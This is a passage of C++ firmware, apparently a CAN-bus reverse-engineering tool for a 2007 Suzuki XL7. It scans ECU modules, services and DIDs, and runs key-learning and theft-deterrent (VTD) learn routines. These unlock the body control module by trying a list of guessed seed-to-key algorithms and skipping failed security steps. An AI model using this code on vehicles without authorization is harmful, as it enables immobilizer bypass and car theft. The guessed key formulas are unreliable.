    // GMLAN DID 0xCC = ECUHardwarePartNumber → use as HW version
    len = 0;
    if (gmlanReadDID(0xCC, data, len, mod.tx_id, mod.rx_id) && len > 0) {
        uint8_t copyLen = (len > 31) ? 31 : len;
        memcpy(mod.hw_version, data, copyLen);
        mod.hw_version[copyLen] = '\0';
        mod.discovered_gmlan_dids[mod.discovered_gmlan_did_count++] = 0xCC;
    }
    feedWatchdog();
    
    // GMLAN DID 0xDB = ECUSerialNumber
    len = 0;
    if (gmlanReadDID(0xDB, data, len, mod.tx_id, mod.rx_id) && len > 0) {
        mod.discovered_gmlan_dids[mod.discovered_gmlan_did_count++] = 0xDB;
    }
    
    // Check GMLAN InitiateDiagnosticOperation (not UDS DiagSession!)
    if (gmlanInitiateDiagOp(GMLAN_IDO_DISABLE_ALL_DTCS, mod.tx_id, mod.rx_id)) {
        mod.supports_extended_session = true;  // Closest equivalent
        gmlanReturnToNormal(mod.tx_id, mod.rx_id);
    }
    feedWatchdog();
    
    // Check GMLAN Security Access (2-byte key)
    uint8_t seed[32]; uint8_t seedLen = 0;
    if (gmlanRequestSeed(GMLAN_SA_SPS_REQUEST_SEED, seed, seedLen, mod.tx_id, mod.rx_id)) {
        mod.supports_security_access = true;
        mod.security_type = 0;  // SPS
    }
    feedWatchdog();
    
    // Try ReportProgrammingState
    uint8_t progState = 0;
    if (gmlanReportProgrammingState(progState, mod.tx_id, mod.rx_id)) {
        mod.programming_state = progState;
    }
    feedWatchdog();
    
    Serial.printf("[GMLAN] Module %s: VIN=%s SW=%s HW=%s DIDs=%u\n",
                  mod.name, mod.vin, mod.sw_version, mod.hw_version,
                  mod.discovered_gmlan_did_count);
}

String SuzukiReverseEngineering::exportDiscoveredModulesJSON() {
    JsonDocument doc;
    JsonArray arr = doc.to<JsonArray>();
    
    for (uint8_t i = 0; i < discoveredModuleCount_; i++) {
        DiscoveredModule& m = discoveredModules_[i];
        JsonObject obj = arr.add<JsonObject>();
        obj["idx"] = i;
        obj["name"] = m.name;
        obj["tx"] = String("0x") + String(m.tx_id, HEX);
        obj["rx"] = String("0x") + String(m.rx_id, HEX);
        obj["bus"] = m.is_swcan ? "SWCAN" : "CANHS";
        obj["protocol"] = (m.protocol == PROTO_GMLAN) ? "GMLAN" : "UDS";
        obj["sw"] = m.sw_version;
        obj["hw"] = m.hw_version;
        obj["vin"] = m.vin;
        obj["ext_session"] = m.supports_extended_session;
        obj["prog_session"] = m.supports_programming_session;
        obj["security"] = m.supports_security_access;
        obj["unlocked"] = m.security_unlocked;
        obj["session"] = m.current_session;
        if (m.protocol == PROTO_GMLAN) {
            obj["gmlan_addr_scheme"] = m.gmlan_addr_scheme;
            obj["gmlan_prog_state"] = m.programming_state;
            obj["gmlan_dids_found"] = m.discovered_gmlan_did_count;
        }
    }
    
    String result;
    serializeJson(doc, result);
    return "{\"modules\":" + result + "}";
}

// ═══════════════════════════════════════════════════════════════════════
//  SERVICE SCANNER
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::startServiceScan(bool use_canhs) {
    serviceScanCount_ = 0;
    serviceScanIdx_ = 0;
    serviceScanUseCANHS_ = use_canhs;
    serviceScanModuleIdx_ = 0xFF; // Use default addresses
    advancedOpState_ = OP_SERVICE_SCAN;
    lastServiceScanMs_ = 0;
    Serial.println("[REVENG] Starting service scan...");
}

void SuzukiReverseEngineering::startServiceScanOnModule(uint8_t module_idx) {
    if (module_idx >= discoveredModuleCount_) return;
    serviceScanCount_ = 0;
    serviceScanIdx_ = 0;
    serviceScanModuleIdx_ = module_idx;
    serviceScanUseCANHS_ = !discoveredModules_[module_idx].is_swcan;
    advancedOpState_ = OP_SERVICE_SCAN;
    lastServiceScanMs_ = 0;
    Serial.printf("[REVENG] Starting service scan on %s...\n", discoveredModules_[module_idx].name);
}

void SuzukiReverseEngineering::stopServiceScan() {
    advancedOpState_ = OP_IDLE;
}

void SuzukiReverseEngineering::updateServiceScan() {
    uint32_t now = millis();
    if (now - lastServiceScanMs_ < 200) return;
    lastServiceScanMs_ = now;
    
    // Select appropriate service array based on bus type
    bool isGMLAN = !serviceScanUseCANHS_;
    if (serviceScanModuleIdx_ < discoveredModuleCount_) {
        isGMLAN = (discoveredModules_[serviceScanModuleIdx_].protocol == PROTO_GMLAN);
    }
    const uint8_t* scanServices = isGMLAN ? SCAN_SERVICES_GMLAN : SCAN_SERVICES_UDS;
    uint8_t scanCount = isGMLAN ? SCAN_SERVICES_GMLAN_COUNT : SCAN_SERVICES_UDS_COUNT;
    
    if (serviceScanIdx_ >= scanCount) {
        advancedOpState_ = OP_COMPLETE;
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Service scan complete: %u supported (%s)",
                 serviceScanCount_, isGMLAN ? "GMLAN" : "UDS");
        Serial.printf("[REVENG] Service scan complete: %u/%u supported (%s)\n",
                      serviceScanCount_, scanCount, isGMLAN ? "GMLAN" : "UDS");
        return;
    }
    
    uint8_t sid = scanServices[serviceScanIdx_];
    UDSClient* uds = selectUDS(serviceScanUseCANHS_);
    if (!uds) { advancedOpState_ = OP_ERROR; return; }
    
    if (serviceScanModuleIdx_ < discoveredModuleCount_) {
        DiscoveredModule& mod = discoveredModules_[serviceScanModuleIdx_];
        configureUDS(uds, mod.tx_id, mod.rx_id, 500);
    } else {
        configureUDS(uds, serviceScanUseCANHS_ ? 0x7E0 : 0x7E0,
                          serviceScanUseCANHS_ ? 0x7E8 : 0x7E8, 500);
    }
    
    ServiceScanResult& r = serviceScanResults_[serviceScanIdx_];
    r.sid = sid;
    r.supported = uds->probeService(sid);
    r.nrc = r.supported ? 0 : uds->getLastNRC();
    snprintf(r.name, sizeof(r.name), "%s",
             isGMLAN ? gmlanServiceToString(sid) : serviceToString(sid));
    
    if (r.supported) {
        serviceScanCount_++;
        Serial.printf("[REVENG] SID 0x%02X (%s): SUPPORTED [%s]\n",
                      sid, r.name, isGMLAN ? "GMLAN" : "UDS");
    }
    
    serviceScanIdx_++;
    feedWatchdog();
}

const ServiceScanResult* SuzukiReverseEngineering::getServiceScanResults(uint8_t& count) const {
    count = serviceScanIdx_; // Return how many have been scanned so far
    return serviceScanResults_;
}

// ═══════════════════════════════════════════════════════════════════════
//  DID SCANNER
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::startDIDScan(uint16_t start_did, uint16_t end_did, bool use_canhs) {
    didScanActive_ = true;
    didScanStart_ = start_did;
    didScanEnd_ = end_did;
    didScanCurrent_ = start_did;
    didScanUseCANHS_ = use_canhs;
    didResultCount_ = 0;
    lastDIDScanMs_ = 0;
    Serial.printf("[REVENG] DID scan 0x%04X→0x%04X on %s\n",
                  start_did, end_did, use_canhs ? "CANHS" : "SWCAN");
}

void SuzukiReverseEngineering::stopDIDScan() {
    didScanActive_ = false;
    Serial.printf("[REVENG] DID scan stopped: %u found\n", didResultCount_);
}

uint16_t SuzukiReverseEngineering::getDIDScanProgress() const {
    if (!didScanActive_ || didScanEnd_ <= didScanStart_) return 0;
    return ((didScanCurrent_ - didScanStart_) * 100) / (didScanEnd_ - didScanStart_);
}

const DIDResult* SuzukiReverseEngineering::getDIDResults(uint16_t& count) const {
    count = didResultCount_;
    return didResults_;
}

String SuzukiReverseEngineering::buildDIDScanJSON() const {
    StaticJsonDocument<3072> doc;
    doc["type"] = "did_scan";
    doc["active"] = didScanActive_;
    doc["current"] = didScanCurrent_;
    doc["start"] = didScanStart_;
    doc["end"] = didScanEnd_;
    doc["found"] = didResultCount_;
    doc["canhs"] = didScanUseCANHS_;
    uint16_t total = (didScanEnd_ > didScanStart_) ? (uint16_t)(didScanEnd_ - didScanStart_ + 1) : 1;
    uint16_t done = didScanActive_ ? (uint16_t)(didScanCurrent_ - didScanStart_) : total;
    doc["progress"] = total > 0 ? (done * 100 / total) : 100;

    JsonArray arr = doc.createNestedArray("results");
    for (uint16_t i = 0; i < didResultCount_ && i < 32; i++) {
        JsonObject o = arr.createNestedObject();
        const DIDResult& r = didResults_[i];
        char dh[8]; sprintf(dh, "0x%04X", r.did);
        o["did"] = dh;
        o["len"] = r.length;
        o["desc"] = r.description;
        // Hex data
        char hex[192] = "";
        for (uint8_t j = 0; j < r.length && j < 64; j++) { char t[4]; sprintf(t, "%02X ", r.data[j]); strcat(hex, t); }
        o["hex"] = hex;
        // Try ASCII decode
        bool isAscii = (r.length > 2);
        for (uint8_t j = 0; j < r.length && isAscii; j++) { if (r.data[j] < 0x20 || r.data[j] > 0x7E) isAscii = false; }
        if (isAscii) { char asc[65]; memcpy(asc, r.data, r.length); asc[r.length] = 0; o["ascii"] = asc; }
    }

    String out;
    serializeJson(doc, out);
    return out;
}

String SuzukiReverseEngineering::buildModuleDiscoveryJSON() const {
    StaticJsonDocument<2048> doc;
    doc["type"] = "module_discovery";
    doc["active"] = (advancedOpState_ == OP_MODULE_SCAN);
    doc["status"] = advancedOpStatus_;
    doc["found"] = discoveredModuleCount_;
    doc["scanned"] = discoveryScanIdx_;
    doc["total"] = KNOWN_ECU_COUNT;
    uint8_t progress = (KNOWN_ECU_COUNT > 0) ? (discoveryScanIdx_ * 100 / KNOWN_ECU_COUNT) : 100;
    doc["progress"] = progress;

    JsonArray arr = doc.createNestedArray("modules");
    for (uint8_t i = 0; i < discoveredModuleCount_ && i < 16; i++) {
        JsonObject o = arr.createNestedObject();
        const DiscoveredModule& m = discoveredModules_[i];
        o["name"] = m.name;
        char txh[8]; sprintf(txh, "0x%03X", m.tx_id);
        char rxh[8]; sprintf(rxh, "0x%03X", m.rx_id);
        o["tx"] = txh;
        o["rx"] = rxh;
        o["bus"] = m.is_swcan ? "SWCAN" : "CANHS";
        o["protocol"] = (m.protocol == PROTO_GMLAN) ? "GMLAN" : "UDS";
        o["sw"] = m.sw_version;
        o["hw"] = m.hw_version;
    }

    String out;
    serializeJson(doc, out);
    return out;
}

// ═══════════════════════════════════════════════════════════════════════
//  KEY LEARNING / ECM PAIRING / BCM CONFIG (REAL)
// ═══════════════════════════════════════════════════════════════════════

bool SuzukiReverseEngineering::startKeyLearning() {
    advancedOpState_ = OP_KEY_LEARNING;
    advancedOpStep_ = 0;
    advancedOpLastMs_ = millis();
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Key Learning: Starting...");
    Serial.println("[REVENG] KEY LEARNING INITIATED");
    return true;
}

void SuzukiReverseEngineering::updateKeyLearning() {
    uint32_t now = millis();
    if (now - advancedOpLastMs_ < 500) return;
    advancedOpLastMs_ = now;
    
    UDSClient* uds = swUds_; // Key learning via SWCAN (BCM/TDM)
    if (!uds) { advancedOpState_ = OP_ERROR; return; }
    
    switch (advancedOpStep_) {
        case 0: // Enter extended session on BCM
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Step 1: Extended Session BCM");
            configureUDS(uds, 0x7E0, 0x7E8);
            if (uds->diagnosticSessionControl(0x03)) {
                advancedOpStep_ = 1;
            } else {
                lastError_ = "Failed to enter extended session on BCM";
                advancedOpState_ = OP_ERROR;
            }
            break;
            
        case 1: // Security unlock on BCM
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Step 2: Security Unlock BCM");
            {
                uint8_t seed[32], seedLen = 0;
                if (uds->requestSeed(0x01, seed, &seedLen)) {
                    if (seedLen == 0) {
                        advancedOpStep_ = 2; // Already unlocked
                    } else {
                        uint32_t seedVal = 0;
                        for (uint8_t i = 0; i < seedLen && i < 4; i++) seedVal = (seedVal << 8) | seed[i];
                        
                        // Try known algorithms
                        bool unlocked = false;
                        for (uint8_t algo = 0; algo < ALGO_COUNT && !unlocked; algo++) {
                            uint32_t key = calculateSeedToKey(seedVal, 0x01, (SecurityAlgo)algo);
                            uint8_t kb[4] = {(uint8_t)(key>>24),(uint8_t)(key>>16),(uint8_t)(key>>8),(uint8_t)key};
                            uint8_t kl = (seedLen <= 2) ? 2 : 4;
                            if (uds->sendKey(0x01, (kl == 2) ? &kb[2] : kb, kl)) {
                                unlocked = true;
                                advancedOpStep_ = 2;
                                Serial.printf("[REVENG] BCM unlocked with algo %s\n", algoToString((SecurityAlgo)algo));
                            }
                            feedWatchdog();
                            if (!unlocked) {
                                delay(100);
                                uds->requestSeed(0x01, seed, &seedLen);
                                seedVal = 0;
                                for (uint8_t j = 0; j < seedLen && j < 4; j++) seedVal = (seedVal << 8) | seed[j];
                            }
                        }
                        if (!unlocked) {
                            lastError_ = "Cannot unlock BCM security";
                            advancedOpState_ = OP_ERROR;
                        }
                    }
                } else {
                    lastError_ = "Seed request failed";
                    advancedOpState_ = OP_ERROR;
                }
            }
            break;
            
        case 2: // Start key learning routine
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Step 3: Key Learning Routine");
            if (uds->routineControl(0x01, 0x0001)) { // StartRoutine, KeyLearning
                advancedOpStep_ = 3;
                Serial.println("[REVENG] Key learning routine started");
            } else {
                // Try alternative routine IDs
                if (uds->routineControl(0x01, 0xFF01)) {
                    advancedOpStep_ = 3;
                } else {
                    lastError_ = "Key learning routine failed";
                    advancedOpState_ = OP_ERROR;
                }
            }
            break;
            
        case 3: // Wait for key insertion / cycle
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Step 4: Insert key and turn to ON");
            sendTesterPresent(false); // Keep session alive
            advancedOpStep_ = 4;
            break;
            
        case 4: // Complete
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Key Learning COMPLETE");
            advancedOpState_ = OP_COMPLETE;
            Serial.println("[REVENG] KEY LEARNING COMPLETE");
            break;
    }
    feedWatchdog();
}

// ═══════════════════════════════════════════════════════════════════════
//  VTD LEARN — GMLAN SPS PROCEDURE (Type 3 PK3+ / TDM integrado en BCM)
// ═══════════════════════════════════════════════════════════════════════
//  Secuencia SPS real para V.T.D. Vehicle Theft Deterrent Learn:
//    1. Probe BCM diagnostic address (try 0x241, 0x244, 0x7E0)
//    2. InitiateDiagnosticOperation (0x10 0x02)
//    3. DisableNormalCommunication (0x28)
//    4. SecurityAccess seed/key (0x27 0x01/0x02)
//    5. ProgrammingMode RequestProgramming (0xA5 0x01)
//    6. ProgrammingMode EnableProgramming (0xA5 0x03)
//    7. Start VTD Learn (DeviceControl 0xAE / WriteDID 0x3B)
//    8. TesterPresent loop for 10 minutes
//    9. ReturnToNormal (0x20)
//   10. ClearDTCs (0x04)
// ═══════════════════════════════════════════════════════════════════════

// BCM address candidates on SWCAN (GMLAN LS)
static const struct { uint32_t tx; uint32_t rx; const char* name; } VTD_BCM_ADDRS[] = {
    { 0x241, 0x641, "BCM-0x241" },
    { 0x244, 0x644, "BCM-0x244" },
    { 0x7E0, 0x7E8, "Functional" },
    { 0x24B, 0x64B, "BCM-0x24B" },
};
static const uint8_t VTD_BCM_ADDR_COUNT = sizeof(VTD_BCM_ADDRS) / sizeof(VTD_BCM_ADDRS[0]);

// GMLAN security key algorithms to try (2-byte keys)
static uint16_t vtdCalcKey(uint16_t seed, uint8_t algo) {
    switch (algo) {
        case 0: return seed ^ 0xCAFE;                          // Common GM XOR
        case 1: return (seed + 0x1234) & 0xFFFF;               // Additive
        case 2: return ((seed << 1) | (seed >> 15)) ^ 0xB853;  // Rotate+XOR
        case 3: return ~seed & 0xFFFF;                          // Complement
        case 4: return ((seed >> 1) + 0x5555) & 0xFFFF;        // Shift+Add
        case 5: return (seed * 0x41C6 + 0x4E6D) & 0xFFFF;      // LCG
        case 6: return seed ^ 0xDEAD;                           // Alt XOR
        case 7: return (seed ^ 0xFFFF) + 1;                     // Neg
        default: return seed ^ 0xFFFF;
    }
}
static const uint8_t VTD_KEY_ALGO_COUNT = 8;

bool SuzukiReverseEngineering::startVTDLearn() {
    if (advancedOpState_ != OP_IDLE && advancedOpState_ != OP_COMPLETE && advancedOpState_ != OP_ERROR) {
        lastError_ = "Another operation is running";
        return false;
    }
    advancedOpState_ = OP_VTD_LEARN;
    vtdStep_         = VTD_PROBE_BCM;
    vtdAddrIdx_      = 0;
    vtdAlgoIdx_      = 0;
    vtdRetryCount_   = 0;
    vtdTimerStart_   = 0;
    vtdLastTP_       = 0;
    vtdSeedVal_      = 0;
    vtdSeedLen_      = 0;
    vtdStartLearnSub_ = 0;
    advancedOpStep_  = 0;
    advancedOpLastMs_ = millis();
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "VTD Learn: Probing BCM...");

    Serial.println("╔═══════════════════════════════════════════════════════╗");
    Serial.println("║  VTD LEARN — GMLAN SPS Procedure (Type 3 PK3+)      ║");
    Serial.println("║  Suzuki XL7 2007 — BCM integrated TDM               ║");
    Serial.println("╚═══════════════════════════════════════════════════════╝");
    return true;
}

void SuzukiReverseEngineering::stopVTDLearn() {
    if (advancedOpState_ == OP_VTD_LEARN) {
        // Try to return BCM to normal before stopping
        uint8_t reqRtn[1] = { GMLAN_SID_RETURN_TO_NORMAL };
        uint8_t resp[16]; uint16_t rLen = sizeof(resp);
        vtdPauseTDM();
        gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, reqRtn, 1, resp, rLen);
        vtdResumeTDM();

        advancedOpState_ = OP_IDLE;
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "VTD Learn: Stopped by user");
        Serial.println("[VTD] ⏹ VTD Learn STOPPED by user");
    }
}

// ─── TDM micro-pause helpers ────────────────────────────────────────
// Only pause TDM TX during the brief GMLAN send/receive window (~200ms)
// to prevent 0x641 collision, then immediately resume so BCM keeps
// seeing valid key presence and stays awake.
void SuzukiReverseEngineering::vtdPauseTDM() {
    if (tdm_ && !tdm_->isTxPaused()) {
        tdm_->pauseTx();
    }
}
void SuzukiReverseEngineering::vtdResumeTDM() {
    if (tdm_ && tdm_->isTxPaused()) {
        tdm_->resumeTx();
    }
}

// Helper: send GMLAN single-SID frame to current BCM address
// Micro-pauses TDM TX around the diagnostic exchange to avoid 0x641 collision
// timeout defaults to 500ms (was 3000ms via gmlanSendRaw default — reduced to
// prevent long TDM blackouts during FSM steps)
bool SuzukiReverseEngineering::vtdGMLANSend(uint8_t sid, const uint8_t* payload, uint8_t payLen,
                                             uint8_t* resp, uint16_t& respLen, uint32_t timeout) {
    uint8_t req[16];
    req[0] = sid;
    if (payLen > 0 && payload) memcpy(&req[1], payload, payLen);
    vtdPauseTDM();
    bool ok = gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, req, 1 + payLen, resp, respLen, timeout);
    vtdResumeTDM();
    return ok;
}

// ─── Direct CAN-level TesterPresent ─────────────────────────────────
// Bypasses entire IsoTP/UDS stack (no flushRx, no configureUDS).
// Sends raw CAN Single Frame [01 3E 00...] on 0x241.
// Reads bus for up to 100ms looking for 0x641 positive response [01 7E ...].
// Total TDM pause: ~20-30ms typical (sendMessage ~15ms + read loop).
//
// This eliminates:
//  - flushRx(50ms) dead time
//  - IsoTP/UDS overhead
//  - TWAI reinstall issues from sendAndReceive
//
bool SuzukiReverseEngineering::vtdDirectTP() {
    if (!swcan_) return false;

    // Build IsoTP Single Frame: [PCI=0x01] [SID=0x3E] [pad...]
    uint8_t txData[8] = { 0x01, GMLAN_SID_TESTER_PRESENT, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };

    vtdPauseTDM();

    // Send raw CAN frame (handles TWAI mode switch internally)
    bool sent = swcan_->sendMessage(vtdBcmTx_, txData, 8);
    if (!sent) {
        vtdResumeTDM();
        return false;
    }

    // Read bus for up to 100ms looking for BCM response on 0x641
    // BCM responds in 10-35ms when alive
    uint32_t t0 = millis();
    bool gotResponse = false;
    uint8_t nrc = 0;

    while (millis() - t0 < 100) {
        uint32_t rxId = 0;
        uint8_t  rxData[8] = {};
        uint8_t  rxLen = 0;

        if (swcan_->readMessage(rxId, rxData, rxLen)) {
            // Check for our BCM response (0x641)
            if (rxId == vtdBcmRx_ && rxLen >= 2) {
                uint8_t pciLen = rxData[0] & 0x0F;
                if ((rxData[0] & 0xF0) == 0x00 && pciLen >= 1) {
                    // Single Frame from BCM
                    if (rxData[1] == (GMLAN_SID_TESTER_PRESENT + 0x40)) {
                        gotResponse = true;
                        break;
                    }
                    if (rxData[1] == 0x7F && pciLen >= 3) {
                        nrc = rxData[3];
                        break;  // Negative response
                    }
                }
            }
            // Non-matching frame — TDM is paused so 0x641 won't be ours
            // Other bus traffic (0x62C, 0x1F1, etc.) just skip
        }
        delay(1);
    }

    vtdResumeTDM();

    uint32_t dt = millis() - t0;
    if (gotResponse) {
        Serial.printf("[VTD-TP] OK (%lums)\n", dt);
    } else if (nrc != 0) {
        Serial.printf("[VTD-TP] NRC=0x%02X (%lums)\n", nrc, dt);
    } else {
        Serial.printf("[VTD-TP] FAIL — no resp (%lums)\n", dt);
    }

    return gotResponse;
}

bool SuzukiReverseEngineering::vtdTrySecurityAlgorithm(uint16_t seedVal, uint8_t algoIdx) {
    uint16_t key = vtdCalcKey(seedVal, algoIdx);
    uint8_t req[4] = { GMLAN_SID_SECURITY_ACCESS, GMLAN_SA_SPS_SEND_KEY,
                       (uint8_t)(key >> 8), (uint8_t)(key & 0xFF) };
    uint8_t resp[16]; uint16_t rLen = sizeof(resp);

    Serial.printf("[VTD] Algo %u: seed=0x%04X → key=0x%04X ... ", algoIdx, seedVal, key);

    vtdPauseTDM();
    bool sent = gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, req, 4, resp, rLen);
    vtdResumeTDM();
    if (!sent) {
        Serial.println("NO RESPONSE");
        return false;
    }
    if (rLen >= 2 && resp[0] == (GMLAN_SID_SECURITY_ACCESS + 0x40)) {
        Serial.println("✓ ACCEPTED!");
        return true;
    }
    uint8_t nrc = (rLen >= 3) ? resp[2] : 0;
    Serial.printf("✗ NRC=0x%02X (%s)\n", nrc, gmlanNrcToString(nrc));
    return false;
}

uint32_t SuzukiReverseEngineering::getVTDLearnElapsed() const {
    if (vtdTimerStart_ == 0) return 0;
    return (millis() - vtdTimerStart_) / 1000;
}

String SuzukiReverseEngineering::buildVTDLearnJSON() const {
    char buf[256];
    const char* stepNames[] = {
        "PROBE_BCM","INIT_DIAG","DISABLE_COMM","SEC_SEED","SEC_KEY",
        "PROG_REQUEST","PROG_ENABLE","START_LEARN","TIMER_ACTIVE",
        "RETURN_NORMAL","CLEAR_DTCS","COMPLETE","FAILED"
    };
    uint8_t si = (vtdStep_ < 13) ? vtdStep_ : 12;
    uint32_t elapsed = getVTDLearnElapsed();
    uint32_t remaining = (vtdStep_ == VTD_TIMER_ACTIVE && elapsed < VTD_TIMER_SECONDS)
                         ? (VTD_TIMER_SECONDS - elapsed) : 0;
    snprintf(buf, sizeof(buf),
        "{\"type\":\"vtd_status\",\"running\":%s,\"step\":\"%s\",\"stepNum\":%u,"
        "\"bcm\":\"0x%03X/0x%03X\",\"elapsed\":%u,\"remaining\":%u,\"status\":\"%s\"}",
        (advancedOpState_ == OP_VTD_LEARN) ? "true" : "false",
        stepNames[si], (unsigned)vtdStep_,
        vtdBcmTx_, vtdBcmRx_, elapsed, remaining, advancedOpStatus_);
    return String(buf);
}

void SuzukiReverseEngineering::updateVTDLearn() {
    uint32_t now = millis();
    // Rate-limit steps (except timer which has its own cadence)
    if (vtdStep_ != VTD_TIMER_ACTIVE && (now - advancedOpLastMs_ < 400)) return;
    advancedOpLastMs_ = now;

    uint8_t resp[64];
    uint16_t rLen;

    switch (vtdStep_) {

    // ─── STEP 0: Probe BCM diagnostic address ──────────────────────
    case VTD_PROBE_BCM: {
        if (vtdAddrIdx_ >= VTD_BCM_ADDR_COUNT) {
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                     "FAILED: No BCM response on any address");
            Serial.println("[VTD] ✗ No BCM responded on any diagnostic address!");
            vtdStep_ = VTD_FAILED;
            advancedOpState_ = OP_ERROR;
            break;
        }
        vtdBcmTx_ = VTD_BCM_ADDRS[vtdAddrIdx_].tx;
        vtdBcmRx_ = VTD_BCM_ADDRS[vtdAddrIdx_].rx;
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Probing %s (0x%03X→0x%03X)...",
                 VTD_BCM_ADDRS[vtdAddrIdx_].name, vtdBcmTx_, vtdBcmRx_);

        // Send TesterPresent (0x3E) to see if BCM responds
        uint8_t tpReq[1] = { GMLAN_SID_TESTER_PRESENT };
        rLen = sizeof(resp);
        configureUDS(swUds_, vtdBcmTx_, vtdBcmRx_, 1500);

        Serial.printf("[VTD] Probe %s (0x%03X→0x%03X) ... ",
                      VTD_BCM_ADDRS[vtdAddrIdx_].name, vtdBcmTx_, vtdBcmRx_);

        vtdPauseTDM();
        if (gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, tpReq, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_TESTER_PRESENT + 0x40)) {
            vtdResumeTDM();
            Serial.printf("✓ BCM FOUND!\n");
            Serial.printf("[VTD] ═══ Using %s (TX=0x%03X RX=0x%03X) ═══\n",
                          VTD_BCM_ADDRS[vtdAddrIdx_].name, vtdBcmTx_, vtdBcmRx_);
            vtdStep_ = VTD_INIT_DIAG;
        } else {
            // Also try with ReportProgrammingState (0xA2) as alternative probe
            uint8_t rpsReq[1] = { GMLAN_SID_REPORT_PROG_STATE };
            rLen = sizeof(resp);
            if (gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, rpsReq, 1, resp, rLen) &&
                rLen >= 1 && resp[0] == (GMLAN_SID_REPORT_PROG_STATE + 0x40)) {
                vtdResumeTDM();
                Serial.printf("✓ BCM FOUND (via 0xA2)! ProgState=0x%02X\n",
                              rLen >= 2 ? resp[1] : 0xFF);
                vtdStep_ = VTD_INIT_DIAG;
            } else {
                vtdResumeTDM();
                Serial.println("✗ no response");
                vtdAddrIdx_++;
            }
        }
        break;
    }

    // ─── STEP 1: InitiateDiagnosticOperation ────────────────────────
    case VTD_INIT_DIAG: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 1/10: InitiateDiagnosticOperation");
        uint8_t sub = GMLAN_IDO_DISABLE_ALL_DTCS; // 0x02
        rLen = sizeof(resp);

        Serial.printf("[VTD] InitDiagOp (0x10 0x%02X) → 0x%03X ... ", sub, vtdBcmTx_);

        if (vtdGMLANSend(GMLAN_SID_INITIATE_DIAG_OP, &sub, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_INITIATE_DIAG_OP + 0x40)) {
            Serial.println("✓ OK");
            vtdStep_ = VTD_DISABLE_COMM;
        } else {
            // Try alternative subfunc 0x03
            sub = GMLAN_IDO_ENABLE_DTCS_DEVCTRL;
            rLen = sizeof(resp);
            if (vtdGMLANSend(GMLAN_SID_INITIATE_DIAG_OP, &sub, 1, resp, rLen) &&
                rLen >= 1 && resp[0] == (GMLAN_SID_INITIATE_DIAG_OP + 0x40)) {
                Serial.println("✓ OK (sub=0x03)");
                vtdStep_ = VTD_DISABLE_COMM;
            } else {
                Serial.printf("✗ NRC=0x%02X — continuing anyway\n",
                              (rLen >= 3) ? resp[2] : 0xFF);
                vtdStep_ = VTD_DISABLE_COMM; // Continue even on failure
            }
        }
        break;
    }

    // ─── STEP 2: DisableNormalCommunication ──────────────────────────
    case VTD_DISABLE_COMM: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 2/10: DisableNormalCommunication");
        rLen = sizeof(resp);

        Serial.printf("[VTD] DisableNormalComm (0x28) → 0x%03X ... ", vtdBcmTx_);

        if (vtdGMLANSend(GMLAN_SID_DISABLE_NORMAL_COMM, nullptr, 0, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_DISABLE_NORMAL_COMM + 0x40)) {
            Serial.println("✓ OK");
        } else {
            Serial.printf("✗ NRC=0x%02X — continuing\n",
                          (rLen >= 3) ? resp[2] : 0xFF);
        }
        vtdStep_ = VTD_SECURITY_SEED;
        break;
    }

    // ─── STEP 3: SecurityAccess — Request Seed ──────────────────────
    case VTD_SECURITY_SEED: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 3/10: SecurityAccess RequestSeed");
        uint8_t sub = GMLAN_SA_SPS_REQUEST_SEED; // 0x01
        rLen = sizeof(resp);

        Serial.printf("[VTD] SecurityAccess RequestSeed (0x27 0x01) → 0x%03X ... ", vtdBcmTx_);

        if (vtdGMLANSend(GMLAN_SID_SECURITY_ACCESS, &sub, 1, resp, rLen)) {
            if (rLen >= 2 && resp[0] == (GMLAN_SID_SECURITY_ACCESS + 0x40)) {
                if (resp[1] == sub) {
                    // Positive response — extract seed
                    vtdSeedLen_ = (rLen >= 4) ? 2 : (rLen - 2);
                    vtdSeedVal_ = 0;
                    for (uint8_t i = 0; i < vtdSeedLen_ && i < 2; i++)
                        vtdSeedVal_ = (vtdSeedVal_ << 8) | resp[2 + i];

                    if (vtdSeedVal_ == 0) {
                        Serial.println("✓ Already unlocked (seed=0)");
                        vtdStep_ = VTD_PROG_REQUEST;
                    } else {
                        Serial.printf("✓ Seed=0x%04X (%u bytes)\n", vtdSeedVal_, vtdSeedLen_);
                        vtdAlgoIdx_ = 0;
                        vtdStep_ = VTD_SECURITY_KEY;
                    }
                }
            } else {
                uint8_t nrc = (rLen >= 3) ? resp[2] : 0xFF;
                Serial.printf("✗ NRC=0x%02X (%s)\n", nrc, gmlanNrcToString(nrc));
                if (nrc == 0x37) { // requiredTimeDelayNotExpired
                    Serial.println("[VTD] Security timeout — waiting 10s...");
                    vtdRetryCount_++;
                    if (vtdRetryCount_ < 5) {
                        delay(10000);
                        feedWatchdog();
                    } else {
                        vtdStep_ = VTD_PROG_REQUEST; // Skip security, try programming anyway
                    }
                } else {
                    vtdStep_ = VTD_PROG_REQUEST; // Skip security
                }
            }
        } else {
            Serial.println("✗ No response");
            vtdStep_ = VTD_PROG_REQUEST; // Skip security
        }
        break;
    }

